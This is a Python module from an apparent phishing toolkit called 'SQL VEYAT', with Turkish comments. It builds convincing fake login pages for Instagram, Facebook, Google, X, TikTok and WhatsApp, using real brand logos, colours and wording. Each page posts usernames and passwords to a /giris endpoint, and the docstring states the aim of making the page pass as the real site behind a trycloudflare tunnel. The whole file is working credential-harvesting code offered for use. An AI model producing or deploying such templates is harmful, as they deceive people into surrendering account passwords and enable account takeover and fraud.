#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — Phishing marka şablonları (V2.200.0).

Klon alınamadığında (SPA/engel) kullanılan, her markaya özel, gerçekçi
gömülü giriş sayfaları. Amaç: trycloudflare uyarısına rağmen sayfa
"gerçek site" gibi görünsün — doğru logo, renk, başlık, alt bilgi.

Her şablon `{alanlar}` yer tutucularıyla üretilir; kullanıcı ayarları
(başlık, buton metni, renk, logo URL) buraya enjekte edilir.
"""

# Ortak iskelet — marka CSS'i + gövde içeriği doldurulur.
ISKELET = """<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<meta name="theme-color" content="{tema}">
<title>{baslik}</title>
<link rel="icon" href="{favicon}">
<link rel="apple-touch-icon" href="{favicon}">
<style>
  *{{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}}
  body{{font-family:{yazi};background:{arka};display:flex;align-items:center;
       justify-content:center;min-height:100vh;padding:16px}}
  .kart{{background:{kart};border:{kenar};border-radius:{yaricap};padding:{ic};
        width:100%;max-width:380px;text-align:center}}
  .logo{{width:{logo_boy};height:{logo_boy};object-fit:contain;margin:0 auto 18px;display:block}}
  h1{{font-size:20px;font-weight:600;color:{yazi_renk};margin-bottom:6px}}
  .alt{{font-size:13px;color:{soluk};margin-bottom:20px}}
  input{{width:100%;padding:13px;margin-bottom:10px;border:{girdi_kenar};
        border-radius:{girdi_yaricap};font-size:15px;background:{girdi_arka};
        color:{yazi_renk};outline:none}}
  input:focus{{border-color:{vurgu}}}
  button{{width:100%;padding:13px;background:{vurgu};color:{buton_yazi};border:0;
         border-radius:{girdi_yaricap};font-size:15px;font-weight:600;cursor:pointer;margin-top:6px}}
  button:active{{opacity:.85}}
  .ayrac{{display:flex;align-items:center;gap:10px;margin:18px 0;color:{soluk};font-size:12px}}
  .ayrac::before,.ayrac::after{{content:"";flex:1;height:1px;background:{girdi_kenar}}}
  .kucuk{{font-size:12px;color:{soluk};margin-top:16px;line-height:1.5}}
  .kucuk a{{color:{vurgu};text-decoration:none;font-weight:600}}
</style></head><body>
  <div class="kart">
    {logo_html}
    <h1>{baslik}</h1>
    <div class="alt">{alt_metin}</div>
    <form method="POST" action="/giris">
      {alan_html}
      <button type="submit">{buton}</button>
    </form>
    {ekstra}
  </div>
</body></html>
"""

# Marka profilleri — gerçek siteye benzeyen renk/logo/alan düzeni.
# logo: gerçek marka logosu (Wikimedia/SVG CDN — güvenilir, CORS yok)
MARKA = {
    "Instagram": {
        "tema": "#ffffff", "arka": "#fafafa", "kart": "#ffffff",
        "kenar": "1px solid #dbdbdb", "yaricap": "12px", "ic": "36px 32px",
        "yazi": "-apple-system,Roboto,Arial,sans-serif",
        "yazi_renk": "#262626", "soluk": "#8e8e8e", "vurgu": "#0095f6",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dbdbdb",
        "girdi_yaricap": "6px", "girdi_arka": "#fafafa",
        "logo_boy": "56px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/2/2a/Instagram_logo.svg",
        "baslik": "Instagram", "alt_metin": "Arkadaşlarının fotoğraf ve videolarını görmek için giriş yap.",
        "buton": "Giriş Yap",
        "alanlar": [("kullanici", "text", "Telefon numarası, kullanıcı adı veya e-posta"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="ayrac">VEYA</div>'
                  '<div class="kucuk">Hesabın yok mu? <a href="#">Kaydol</a></div>',
    },
    "Facebook": {
        "tema": "#1877f2", "arka": "#f0f2f5", "kart": "#ffffff",
        "kenar": "none", "yaricap": "8px", "ic": "28px 24px",
        "yazi": "Helvetica,Arial,sans-serif",
        "yazi_renk": "#1c1e21", "soluk": "#606770", "vurgu": "#1877f2",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dddfe2",
        "girdi_yaricap": "6px", "girdi_arka": "#fff",
        "logo_boy": "48px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg",
        "baslik": "Facebook", "alt_metin": "Facebook'a giriş yap",
        "buton": "Giriş Yap",
        "alanlar": [("kullanici", "text", "E-posta veya telefon numarası"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="ayrac">VEYA</div>'
                  '<div class="kucuk"><a href="#">Yeni hesap oluştur</a></div>',
    },
    "Google": {
        "tema": "#ffffff", "arka": "#fff", "kart": "#fff",
        "kenar": "1px solid #dadce0", "yaricap": "8px", "ic": "40px 36px",
        "yazi": "Roboto,Arial,sans-serif",
        "yazi_renk": "#202124", "soluk": "#5f6368", "vurgu": "#1a73e8",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #dadce0",
        "girdi_yaricap": "4px", "girdi_arka": "#fff",
        "logo_boy": "40px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/2/2f/Google_2015_logo.svg",
        "baslik": "Oturum açın", "alt_metin": "Devam etmek için Google Hesabınızı kullanın",
        "buton": "İleri",
        "alanlar": [("kullanici", "text", "E-posta veya telefon"),
                    ("sifre", "password", "Şifrenizi girin")],
        "ekstra": '<div class="kucuk">Hesabınız yok mu? <a href="#">Hesap oluşturun</a></div>',
    },
    "X (Twitter)": {
        "tema": "#000000", "arka": "#000", "kart": "#000",
        "kenar": "none", "yaricap": "16px", "ic": "32px 28px",
        "yazi": "-apple-system,Roboto,Arial,sans-serif",
        "yazi_renk": "#e7e9ea", "soluk": "#71767b", "vurgu": "#1d9bf0",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #333",
        "girdi_yaricap": "4px", "girdi_arka": "#000",
        "logo_boy": "36px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/5a/X_icon_2.svg",
        "baslik": "X'e giriş yap", "alt_metin": "",
        "buton": "Giriş yap",
        "alanlar": [("kullanici", "text", "Telefon, e-posta veya kullanıcı adı"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Hesabın yok mu? <a href="#">Kaydol</a></div>',
    },
    "TikTok": {
        "tema": "#000000", "arka": "#000", "kart": "#000",
        "kenar": "1px solid #2f2f2f", "yaricap": "8px", "ic": "32px 24px",
        "yazi": "-apple-system,Roboto,Arial,sans-serif",
        "yazi_renk": "#fff", "soluk": "#a1a1a1", "vurgu": "#fe2c55",
        "buton_yazi": "#fff", "girdi_kenar": "1px solid #2f2f2f",
        "girdi_yaricap": "4px", "girdi_arka": "#121212",
        "logo_boy": "44px",
        "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg",
        "baslik": "TikTok'a giriş yap", "alt_metin": "",
        "buton": "Giriş yap",
        "alanlar": [("kullanici", "text", "E-posta, kullanıcı adı veya telefon"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Hesabın yok mu? <a href="#">Kaydol</a></div>',
    },
    "WhatsApp": {
        "tema": "#00a884", "arka": "#111b21", "kart": "#111b21",
        "kenar": "none", "yaricap": "12px", "ic": "32px 24px",
        "yazi": "Helvetica,Arial,sans-serif",
        "yazi_renk": "#e9edef", "soluk": "#8696a0", "vurgu": "#00a884",
        "buton_yazi": "#111b21", "girdi_kenar": "1px solid #2a3942",
        "girdi_yaricap": "6px", "girdi_arka": "#2a3942",
        "logo_boy": "52px",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg",
        "baslik": "WhatsApp Web", "alt_metin": "Telefonunuzdan QR okutun veya giriş yapın",
        "buton": "Giriş Yap",
        "alanlar": [("kullanici", "text", "Telefon numarası"),
                    ("sifre", "password", "Şifre")],
        "ekstra": '<div class="kucuk">Telefonunuzda WhatsApp → Bağlı cihazlar</div>',
    },
}

# Genel yedek şablon (bilinmeyen marka / özel URL)
GENEL = {
    "tema": "#ffffff", "arka": "#fafafa", "kart": "#ffffff",
    "kenar": "1px solid #dbdbdb", "yaricap": "12px", "ic": "36px 32px",
    "yazi": "-apple-system,Roboto,Arial,sans-serif",
    "yazi_renk": "#262626", "soluk": "#8e8e8e", "vurgu": "#0095f6",
    "buton_yazi": "#fff", "girdi_kenar": "1px solid #dbdbdb",
    "girdi_yaricap": "6px", "girdi_arka": "#fafafa",
    "logo_boy": "0px", "logo": "",
    "baslik": "Giriş Yap", "alt_metin": "Devam etmek için giriş yapın",
    "buton": "Giriş Yap",
    "alanlar": [("kullanici", "text", "Kullanıcı adı veya e-posta"),
                ("sifre", "password", "Şifre")],
    "ekstra": "",
}


def profil(marka):
    """Marka adına göre profil döndür (yoksa GENEL)."""
    return MARKA.get(marka, GENEL)


def sayfa_uret(marka, ayar=None):
    """Marka için HTML üret. `ayar` sözlüğü alanları geçersiz kılar."""
    p = dict(profil(marka))
    ayar = ayar or {}
    # Kullanıcı özelleştirmeleri
    for anahtar in ("baslik", "alt_metin", "buton", "vurgu", "arka",
                    "kart", "yazi_renk", "logo"):
        if ayar.get(anahtar):
            p[anahtar] = ayar[anahtar]
    if ayar.get("logo"):
        p["logo_boy"] = p.get("logo_boy") or "56px"
    if ayar.get("ekstra") is not None:
        p["ekstra"] = ayar["ekstra"]

    # Alanlar
    alanlar = ayar.get("alanlar") or p["alanlar"]
    alan_html = "".join(
        f'<input name="{ad}" type="{tip}" placeholder="{ph}" required>'
        for ad, tip, ph in alanlar
    )
    logo_html = (f'<img class="logo" src="{p["logo"]}" alt="">'
                 if p.get("logo") else "")

    # favicon: gerçek site varsa oradan, yoksa logo
    favicon = ayar.get("favicon") or p.get("logo") or ""
    if favicon and favicon.startswith("/"):
        favicon = ""

    return ISKELET.format(
        tema=p["tema"], arka=p["arka"], kart=p["kart"], kenar=p["kenar"],
        yaricap=p["yaricap"], ic=p["ic"], yazi=p["yazi"],
        yazi_renk=p["yazi_renk"], soluk=p["soluk"], vurgu=p["vurgu"],
        buton_yazi=p["buton_yazi"], girdi_kenar=p["girdi_kenar"],
        girdi_yaricap=p["girdi_yaricap"], girdi_arka=p["girdi_arka"],
        logo_boy=p["logo_boy"], logo_html=logo_html, baslik=p["baslik"],
        alt_metin=p["alt_metin"], buton=p["buton"], alan_html=alan_html,
        ekstra=p["ekstra"], favicon=favicon or p.get("logo") or "",
    )
